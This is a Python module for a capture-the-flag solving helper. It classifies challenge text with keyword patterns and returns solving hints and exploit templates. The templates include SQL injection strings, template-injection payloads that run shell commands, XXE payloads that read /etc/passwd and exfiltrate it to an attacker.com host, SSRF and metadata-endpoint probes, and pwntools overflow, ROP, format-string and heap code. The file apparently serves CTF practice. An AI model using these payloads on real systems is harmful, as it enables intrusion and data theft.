"""
CTF Brain - The Intelligence Core
Pattern matching, reasoning, and challenge analysis
"""

import re
import logging
from typing import List, Dict, Any, Optional, Tuple
from dataclasses import dataclass, field

from config import CTF_CATEGORIES, PRIMITIVE_PATTERNS, KILL_CHAINS
from embedder import SemanticSearch

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)


@dataclass
class ChallengeAnalysis:
    """Analysis result for a CTF challenge"""
    category: str
    confidence: float
    primitives: List[str]
    suggested_tools: List[str]
    kill_chain: List[str]
    similar_writeups: List[Dict[str, Any]]
    hints: List[str]
    attack_vectors: List[str]


@dataclass
class PrimitiveMatch:
    """A matched primitive with context"""
    name: str
    confidence: float
    matched_patterns: List[str]
    context: str


class CTFMindset:
    """
    The CTF-solving mindset encoded as rules and heuristics
    
    Core principles:
    1. Everything is intentional
    2. Look for the smallest crack
    3. Think like a puzzle solver
    4. Reduce to known primitives
    """
    
    # Red flags that indicate intentional clues
    INTENTIONAL_CLUES = {
        "comments": [
            r"<!--.*-->",  # HTML comments
            r"#.*TODO",  # TODO comments
            r"//.*DEBUG",  # Debug comments
            r"/\*.*\*/",  # Multi-line comments
        ],
        "unusual_names": [
            r"flag", r"secret", r"hidden", r"admin", r"debug",
            r"backup", r"old", r"test", r"dev", r"temp"
        ],
        "magic_numbers": [
            r"1337", r"31337", r"0xdeadbeef", r"0xcafebabe",
            r"42", r"0x41414141"
        ],
        "base64_like": [
            r"[A-Za-z0-9+/]{20,}={0,2}"
        ],
        "hex_strings": [
            r"0x[0-9a-fA-F]{8,}",
            r"[0-9a-fA-F]{32,}"  # MD5, SHA hashes
        ]
    }
    
    # Common CTF patterns that lead to flags
    FLAG_PATTERNS = [
        r"flag\{[^}]+\}",
        r"CTF\{[^}]+\}",
        r"[A-Z]{2,10}\{[^}]+\}",  # Generic CTF{...} format
        r"FLAG-[A-Za-z0-9-]+",
        r"flag_[a-z0-9_]+",
    ]
    
    @classmethod
    def find_intentional_clues(cls, content: str) -> List[Dict[str, Any]]:
        """Find things that look intentionally placed (clues)"""
        clues = []
        
        for clue_type, patterns in cls.INTENTIONAL_CLUES.items():
            for pattern in patterns:
                matches = re.finditer(pattern, content, re.IGNORECASE)
                for match in matches:
                    clues.append({
                        "type": clue_type,
                        "value": match.group(),
                        "position": match.start(),
                        "context": content[max(0, match.start()-50):match.end()+50]
                    })
        
        return clues
    
    @classmethod
    def find_potential_flags(cls, content: str) -> List[str]:
        """Find potential flag formats in content"""
        flags = []
        for pattern in cls.FLAG_PATTERNS:
            matches = re.findall(pattern, content)
            flags.extend(matches)
        return list(set(flags))


class PatternMatcher:
    """
    Matches challenge descriptions to known exploit patterns
    Uses both rule-based and semantic matching
    """
    
    def __init__(self):
        self.search = SemanticSearch()
    
    def detect_primitives(self, text: str) -> List[PrimitiveMatch]:
        """Detect exploit primitives in text"""
        text_lower = text.lower()
        matches = []
        
        for primitive, patterns in PRIMITIVE_PATTERNS.items():
            matched_patterns = []
            for pattern in patterns:
                if re.search(pattern, text_lower, re.IGNORECASE):
                    matched_patterns.append(pattern)
            
            if matched_patterns:
                # Calculate confidence based on number of pattern matches
                confidence = min(1.0, len(matched_patterns) * 0.3)
                
                # Find context around first match
                first_match = re.search(matched_patterns[0], text_lower, re.IGNORECASE)
                if first_match:
                    start = max(0, first_match.start() - 100)
                    end = min(len(text), first_match.end() + 100)
                    context = text[start:end]
                else:
                    context = ""
                
                matches.append(PrimitiveMatch(
                    name=primitive,
                    confidence=confidence,
                    matched_patterns=matched_patterns,
                    context=context
                ))
        
        # Sort by confidence
        matches.sort(key=lambda x: x.confidence, reverse=True)
        return matches
    
    def detect_category(self, text: str) -> Tuple[str, float]:
        """Detect challenge category with confidence score"""
        text_lower = text.lower()
        scores = {}
        
        for category, info in CTF_CATEGORIES.items():
            score = 0
            
            # Score based on primitive keywords
            for prim in info.get("primitives", []):
                if prim.replace("_", " ") in text_lower or prim in text_lower:
                    score += 2
            
            # Score based on tool mentions
            for tool in info.get("tools", []):
                if tool.lower() in text_lower:
                    score += 3
            
            # Score based on keywords
            for keyword in info.get("keywords", []):
                if keyword in text_lower:
                    score += 1
            
            if score > 0:
                scores[category] = score
        
        if not scores:
            return "misc", 0.1
        
        best_category = max(scores, key=scores.get)
        max_possible = 20  # Rough max score
        confidence = min(1.0, scores[best_category] / max_possible)
        
        return best_category, confidence
    
    def suggest_tools(self, category: str, primitives: List[str]) -> List[str]:
        """Suggest tools based on category and detected primitives"""
        tools = set()
        
        # Add category-specific tools
        if category in CTF_CATEGORIES:
            tools.update(CTF_CATEGORIES[category].get("tools", []))
        
        # Add primitive-specific tools
        tool_map = {
            "sqli": ["sqlmap", "burpsuite"],
            "xss": ["burpsuite", "xsstrike"],
            "buffer_overflow": ["gdb", "pwntools", "checksec"],
            "rop": ["ropper", "ROPgadget", "pwntools"],
            "format_string": ["gdb", "pwntools"],
            "rsa": ["rsactftool", "factordb", "sage"],
            "padding_oracle": ["padbuster", "python"],
            "memory_forensics": ["volatility", "strings"],
            "pcap": ["wireshark", "tshark", "tcpdump"],
            "steganography": ["binwalk", "steghide", "zsteg", "exiftool"],
        }
        
        for prim in primitives:
            if prim in tool_map:
                tools.update(tool_map[prim])
        
        return list(tools)
    
    def get_kill_chain(self, category: str, primitives: List[str]) -> List[str]:
        """Get appropriate kill chain for the challenge type"""
        # Map categories to kill chain templates
        chain_map = {
            "web": "web_rce",
            "pwn": "pwn_shellcode",
            "crypto": "crypto_decrypt",
            "forensics": "forensics_extract",
            "reversing": "pwn_shellcode",  # Similar approach
        }
        
        chain_key = chain_map.get(category, "forensics_extract")
        return KILL_CHAINS.get(chain_key, [
            "analyze",
            "identify_vulnerability",
            "develop_exploit",
            "capture_flag"
        ])


class CTFBrain:
    """
    The main CTF Brain that combines all intelligence components
    """
    
    def __init__(self):
        self.pattern_matcher = PatternMatcher()
        self.mindset = CTFMindset()
        self.search = SemanticSearch()
    
    def analyze_challenge(
        self,
        description: str,
        files: List[str] = None,
        url: Optional[str] = None
    ) -> ChallengeAnalysis:
        """
        Analyze a CTF challenge and provide solving strategy
        
        Args:
            description: Challenge description or observed behavior
            files: List of provided files
            url: Target URL if web challenge
        """
        # Detect category
        category, category_confidence = self.pattern_matcher.detect_category(description)
        
        # Detect primitives
        primitive_matches = self.pattern_matcher.detect_primitives(description)
        primitives = [p.name for p in primitive_matches[:5]]  # Top 5
        
        # Get confidence (average of category and top primitive)
        if primitive_matches:
            confidence = (category_confidence + primitive_matches[0].confidence) / 2
        else:
            confidence = category_confidence
        
        # Suggest tools
        tools = self.pattern_matcher.suggest_tools(category, primitives)
        
        # Get kill chain
        kill_chain = self.pattern_matcher.get_kill_chain(category, primitives)
        
        # Find similar writeups (if Supabase configured)
        similar = []
        try:
            similar = self.search.find_similar_challenges(description, category=category, limit=5)
        except Exception as e:
            logger.warning(f"Could not search for similar writeups: {e}")
        
        # Generate hints based on mindset
        hints = self._generate_hints(description, category, primitives)
        
        # Identify attack vectors
        attack_vectors = self._identify_attack_vectors(category, primitives, files, url)
        
        return ChallengeAnalysis(
            category=category,
            confidence=confidence,
            primitives=primitives,
            suggested_tools=tools,
            kill_chain=kill_chain,
            similar_writeups=similar,
            hints=hints,
            attack_vectors=attack_vectors
        )
    
    def _generate_hints(
        self,
        description: str,
        category: str,
        primitives: List[str]
    ) -> List[str]:
        """Generate solving hints based on analysis"""
        hints = []
        
        # Category-specific hints
        category_hints = {
            "web": [
                "Check for hidden parameters and endpoints",
                "Look at cookies, headers, and source comments",
                "Try common injection points: forms, URLs, headers",
            ],
            "pwn": [
                "Run checksec to identify protections",
                "Look for dangerous functions: gets, strcpy, sprintf",
                "Check for format string vulnerabilities with %p",
            ],
            "crypto": [
                "Identify the cipher/algorithm first",
                "Look for weaknesses: small keys, reused IVs, bad PRNG",
                "Check if you can influence the encryption process",
            ],
            "reversing": [
                "Start with strings and imports analysis",
                "Look for comparison functions and magic values",
                "Consider dynamic analysis if static is too complex",
            ],
            "forensics": [
                "Check file headers and magic bytes",
                "Look for embedded or hidden data",
                "Examine metadata and timestamps",
            ],
        }
        
        hints.extend(category_hints.get(category, []))
        
        # Primitive-specific hints
        primitive_hints = {
            "sqli": ["Try ' OR '1'='1' -- ", "Check for error messages revealing DB structure"],
            "xss": ["Check for reflected input without encoding", "Try event handlers: onerror, onload"],
            "ssti": ["Test with {{7*7}} or ${7*7}", "Try to access __class__.__mro__"],
            "buffer_overflow": ["Find the exact offset to control EIP/RIP", "Check for canary, PIE, ASLR"],
            "rop": ["Find gadgets with ropper or ROPgadget", "Look for ret2libc if no gadgets"],
            "rsa": ["Check if n is factorable", "Look for common e with small plaintext"],
        }
        
        for prim in primitives:
            if prim in primitive_hints:
                hints.extend(primitive_hints[prim])
        
        # Find intentional clues
        clues = self.mindset.find_intentional_clues(description)
        if clues:
            hints.append(f"Found {len(clues)} potential clues in the challenge (comments, unusual strings)")
        
        return hints[:10]  # Limit to 10 hints
    
    def _identify_attack_vectors(
        self,
        category: str,
        primitives: List[str],
        files: List[str] = None,
        url: Optional[str] = None
    ) -> List[str]:
        """Identify specific attack vectors to try"""
        vectors = []
        
        if category == "web" and url:
            vectors.extend([
                f"Fuzz parameters on {url}",
                "Check robots.txt and sitemap.xml",
                "Directory bruteforce with feroxbuster",
                "Test for injection in all input points",
            ])
        
        if category == "pwn" and files:
            vectors.extend([
                f"Analyze binary with checksec and file",
                "Decompile with Ghidra",
                "Test for crashes with fuzzing",
                "Look for win functions or shell calls",
            ])
        
        if "sqli" in primitives:
            vectors.append("Run sqlmap with --dbs to enumerate databases")
        
        if "buffer_overflow" in primitives:
            vectors.append("Create cyclic pattern to find offset")
            vectors.append("Check for bad characters in payload")
        
        if "rsa" in primitives:
            vectors.append("Factor n using factordb or yafu")
            vectors.append("Check for Wiener attack if e is large")
        
        return vectors
    
    def get_exploit_template(self, category: str, primitive: str) -> str:
        """Get a code template for common exploits"""
        templates = {
            ("pwn", "buffer_overflow"): '''
from pwn import *

# Connect
p = process("./binary")  # or remote("host", port)

# Find offset with cyclic pattern
# cyclic(200)
# cyclic_find(0x61616161)
offset = 40

# Build payload
payload = b"A" * offset
payload += p64(0xdeadbeef)  # Return address

p.sendline(payload)
p.interactive()
''',
            ("pwn", "rop"): '''
from pwn import *

elf = ELF("./binary")
rop = ROP(elf)

# Find gadgets
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]

# Build ROP chain
payload = b"A" * offset
payload += p64(ret)  # Stack alignment
payload += p64(pop_rdi)
payload += p64(next(elf.search(b"/bin/sh")))
payload += p64(elf.symbols["system"])

p.sendline(payload)
p.interactive()
''',
            ("web", "sqli"): '''
# SQLMap command
sqlmap -u "http://target.com/page?id=1" --dbs

# Manual testing
# ' OR '1'='1' --
# ' UNION SELECT NULL,NULL,NULL --
# ' AND 1=1 --
# ' AND SLEEP(5) --
''',
            ("crypto", "rsa"): '''
from Crypto.Util.number import long_to_bytes, inverse
import math

n = ...  # modulus
e = ...  # public exponent  
c = ...  # ciphertext

# Try factoring n
# p, q = factor(n)  # Use factordb or yafu

p = ...
q = ...

phi = (p - 1) * (q - 1)
d = inverse(e, phi)

m = pow(c, d, n)
print(long_to_bytes(m))
''',
            ("crypto", "padding_oracle"): '''
from pwn import *
import requests

def oracle(ct):
    """Return True if padding is valid"""
    r = requests.post(URL, data={"ct": ct.hex()})
    return "error" not in r.text.lower()

def single_block_attack(block, prev_block):
    """Decrypt one block using padding oracle"""
    result = bytearray(16)
    for i in range(15, -1, -1):
        padding = 16 - i
        suffix = bytes([result[j] ^ padding for j in range(i+1, 16)])
        for guess in range(256):
            test = bytes(i) + bytes([guess]) + suffix
            iv = xor(test, prev_block)
            if oracle(iv + block):
                result[i] = guess ^ padding
                break
    return bytes(result)

# Usage:
# plaintext = single_block_attack(ct_block, iv)
''',
            ("crypto", "xor"): '''
from itertools import cycle

def single_byte_xor(ct):
    """Brute force single-byte XOR"""
    for key in range(256):
        pt = bytes([b ^ key for b in ct])
        if pt.isascii() and b"flag" in pt.lower():
            print(f"Key {key}: {pt}")

def repeating_key_xor(ct, keylen):
    """Break repeating-key XOR given key length"""
    key = []
    for i in range(keylen):
        block = ct[i::keylen]
        # Find best single-byte key for this position
        best = max(range(256), key=lambda k: 
            sum(1 for b in block if chr(b^k) in 'etaoinshrdlu '))
        key.append(best)
    return bytes([c ^ k for c, k in zip(ct, cycle(key))])

# Detect key length using Hamming distance
def hamming(a, b):
    return sum(bin(x^y).count('1') for x,y in zip(a,b))
''',
            ("web", "ssti"): '''
# Server-Side Template Injection Payloads

# Detection
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}

# Jinja2 (Python/Flask)
{{config}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[XXX]('id',shell=True,stdout=-1).communicate()}}

# Twig (PHP)
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# FreeMarker (Java)
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Find subprocess.Popen index:
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
{% if c.__name__ == 'Popen' %}{{loop.index0}}{% endif %}
{% endfor %}
''',
            ("web", "xxe"): '''
# XML External Entity Injection

# Basic file read
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

# Blind XXE with external DTD
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>

# evil.dtd (on attacker server):
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;

# PHP expect wrapper (RCE)
<!ENTITY xxe SYSTEM "expect://id">

# SSRF via XXE
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
''',
            ("web", "ssrf"): '''
# Server-Side Request Forgery

# Cloud metadata endpoints
http://169.254.169.254/latest/meta-data/  # AWS
http://169.254.169.254/computeMetadata/v1/  # GCP (add: Metadata-Flavor: Google)
http://169.254.169.254/metadata/instance  # Azure

# Bypass filters
http://127.0.0.1 → http://127.1 → http://0 → http://0.0.0.0
http://localhost → http://[::1] → http://localtest.me
http://2130706433 (decimal) → http://0x7f000001 (hex)

# Protocol wrappers
file:///etc/passwd
gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aINFO%0d%0a  # Redis
dict://127.0.0.1:6379/INFO

# Python script to test
import requests
targets = ["127.0.0.1", "localhost", "0", "169.254.169.254"]
for t in targets:
    r = requests.get(f"{URL}?url=http://{t}/")
    print(f"{t}: {len(r.text)} bytes")
''',
            ("pwn", "format_string"): '''
from pwn import *

# Leak stack values
for i in range(1, 50):
    p = process("./binary")
    p.sendline(f"%{i}$p")  # Positional leak
    print(f"{i}: {p.recvline()}")
    p.close()

# Write primitive (write "value" to "addr")
# %n writes number of bytes printed so far
# Use %hn (2 bytes) or %hhn (1 byte) for precision

def write_what_where(addr, value):
    # Example: overwrite GOT entry
    payload = fmtstr_payload(offset, {addr: value})
    return payload

# Automatic with pwntools
context.binary = ELF("./binary")
p = process()
# Find offset first: AAAA%p.%p.%p... then count
offset = 6  # Example

payload = fmtstr_payload(offset, {elf.got['exit']: elf.sym['win']})
p.sendline(payload)
p.interactive()
''',
            ("pwn", "heap"): '''
from pwn import *

# Tcache poisoning (glibc 2.27+)
# 1. Allocate chunks A, B
# 2. Free B, Free A (tcache: A -> B)  
# 3. Overwrite A's fd to target
# 4. Alloc returns A, next alloc returns target

def tcache_poison(target_addr):
    alloc(0x20)  # chunk A
    alloc(0x20)  # chunk B
    free(1)      # free B
    free(0)      # free A, tcache: A -> B
    
    # Overwrite A's fd (via UAF or overflow)
    edit(0, p64(target_addr))
    
    alloc(0x20)  # returns A
    alloc(0x20)  # returns target_addr!

# House of Force (old, requires heap overflow into top chunk)
# Overwrite top chunk size to -1, then malloc(target - top - 0x10)

# Double free detection bypass (glibc 2.29+)
# Need to corrupt tcache count or use different size bins
''',
            ("reversing", "angr"): '''
import angr
import claripy

# Basic symbolic execution
proj = angr.Project("./binary", auto_load_libs=False)

# Find address that prints "Correct!" or similar
find_addr = 0x401234
avoid_addr = 0x401111

# Create initial state
state = proj.factory.entry_state()

# Symbolic input (e.g., 32 byte flag)
flag = claripy.BVS("flag", 32*8)
state.memory.store(state.regs.rsp + 0x100, flag)

# Explore
simgr = proj.factory.simgr(state)
simgr.explore(find=find_addr, avoid=avoid_addr)

if simgr.found:
    solution = simgr.found[0]
    print(solution.solver.eval(flag, cast_to=bytes))
''',
            ("forensics", "memory"): '''
# Volatility 3 Commands

# Image info
vol -f memory.raw windows.info

# Process list
vol -f memory.raw windows.pslist
vol -f memory.raw windows.pstree

# Network connections
vol -f memory.raw windows.netstat
vol -f memory.raw windows.netscan

# Command history
vol -f memory.raw windows.cmdline
vol -f memory.raw windows.consoles

# File extraction
vol -f memory.raw windows.filescan
vol -f memory.raw windows.dumpfiles --virtaddr 0xXXXX

# Registry
vol -f memory.raw windows.registry.hivelist
vol -f memory.raw windows.registry.printkey --key "SAM\\Domains\\Account\\Users"

# Malware hunting
vol -f memory.raw windows.malfind
vol -f memory.raw windows.hollowprocesses

# Hashdump
vol -f memory.raw windows.hashdump
''',
            ("forensics", "pcap"): '''
# Tshark one-liners

# HTTP requests
tshark -r capture.pcap -Y "http.request" -T fields -e http.host -e http.request.uri

# Extract files
tshark -r capture.pcap --export-objects http,./extracted/

# DNS queries
tshark -r capture.pcap -Y "dns.qry.name" -T fields -e dns.qry.name | sort -u

# Follow TCP stream
tshark -r capture.pcap -z "follow,tcp,ascii,0"

# Credentials
tshark -r capture.pcap -Y "http.authbasic"
tshark -r capture.pcap -Y "ftp.request.command == PASS"

# Python with scapy
from scapy.all import *
pkts = rdpcap("capture.pcap")
for pkt in pkts:
    if pkt.haslayer(Raw):
        data = pkt[Raw].load
        if b"flag" in data.lower():
            print(data)
''',
        }
        
        key = (category, primitive)
        return templates.get(key, f"# No template for {category}/{primitive}")


# Singleton instance
_brain = None

def get_brain() -> CTFBrain:
    """Get singleton CTF Brain instance"""
    global _brain
    if _brain is None:
        _brain = CTFBrain()
    return _brain


if __name__ == "__main__":
    brain = CTFBrain()
    
    # Test analysis
    test_description = """
    The website has a login page at /login. When we enter a single quote
    in the username field, we get a MySQL error. The flag is stored in
    the database somewhere.
    """
    
    analysis = brain.analyze_challenge(test_description, url="http://target.com/login")
    
    print(f"Category: {analysis.category} (confidence: {analysis.confidence:.2f})")
    print(f"Primitives: {analysis.primitives}")
    print(f"Tools: {analysis.suggested_tools}")
    print(f"Kill chain: {analysis.kill_chain}")
    print(f"Hints: {analysis.hints}")
    print(f"Attack vectors: {analysis.attack_vectors}")
